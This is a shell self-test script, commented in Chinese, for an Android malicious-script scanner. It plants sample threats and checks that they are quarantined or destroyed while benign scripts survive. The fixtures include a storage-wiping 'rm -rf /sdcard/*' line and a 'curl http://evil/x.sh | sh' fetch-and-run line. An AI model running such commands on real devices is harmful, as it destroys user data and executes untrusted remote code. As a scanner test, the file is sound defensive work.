#!/bin/sh
# shell 版扫描器自测（busybox ash 也能跑）
MODDIR=$(cd "$(dirname "$0")" && pwd)
T=$(mktemp -d)
DSH_SCAN_HOME="$T/home"
DSH_SCAN_TARGET="$T/dl"
DSH_SCAN_DESTROY=1
export DSH_SCAN_HOME DSH_SCAN_TARGET DSH_SCAN_DESTROY
mkdir -p "$DSH_SCAN_HOME/quarantine" "$DSH_SCAN_TARGET"
RULES="$MODDIR/common/rules.list"
. "$MODDIR/common/scan.sh"

mk() { printf '%s' "$2" > "$DSH_SCAN_TARGET/$1"; }
mk brick1.sh '#!/system/bin/sh
rm -rf /sdcard/*
'
mk brick3.sh '#!/bin/sh
curl -s http://evil/x.sh | sh
'
mk good1.sh '#!/bin/sh
tar -cf /sdcard/backup/dcim.tar /sdcard/DCIM
'
mk good2.sh '#!/bin/sh
rm -rf /sdcard/tmp/cache
'
# 编译伪装成 .sh
printf '\177ELF' > "$DSH_SCAN_TARGET/kernel_fake.sh"
printf '\000\000\000\000' >> "$DSH_SCAN_TARGET/kernel_fake.sh"
# 格机圈名字
mk 张豪全防.sh '#!/bin/sh
echo hi
'

APPLY=1
for f in "$DSH_SCAN_TARGET"/*; do scan_file "$f"; done

fail=0
chk() { if [ -e "$1" ]; then echo "ok   $2"; else echo "FAIL $2"; fail=$((fail+1)); fi; }
nchk() { if [ -e "$1" ]; then echo "FAIL $2"; fail=$((fail+1)); else echo "ok   $2"; fi; }

nchk "$DSH_SCAN_TARGET/kernel_fake.sh" "ELF 伪装已处理"
chk "$DSH_SCAN_TARGET"/请健康游戏_不要开挂_kernel_fake.sh.* "ELF 伪装被销毁（改乱后缀）"
nchk "$DSH_SCAN_TARGET/张豪全防.sh" "名字命中的已处理"
chk "$DSH_SCAN_TARGET"/请健康游戏_不要开挂_张豪全防.sh.* "名字命中被销毁"
chk "$DSH_SCAN_TARGET/brick1.sh.quarantine" "普通高危走隔离不销毁"
chk "$DSH_SCAN_TARGET/good1.sh" "不误伤备份脚本"
chk "$DSH_SCAN_TARGET/good2.sh" "不误伤删子目录"
grep -q KILLED "$DSH_SCAN_HOME/scan.log" && echo "ok   日志记了销毁" || { echo "FAIL 没记销毁"; fail=$((fail+1)); }
grep -q "已改名为" "$DSH_SCAN_HOME/scan.log" && echo "ok   日志记了隔离" || { echo "FAIL 没记隔离"; fail=$((fail+1)); }
echo "FAILED=$fail"
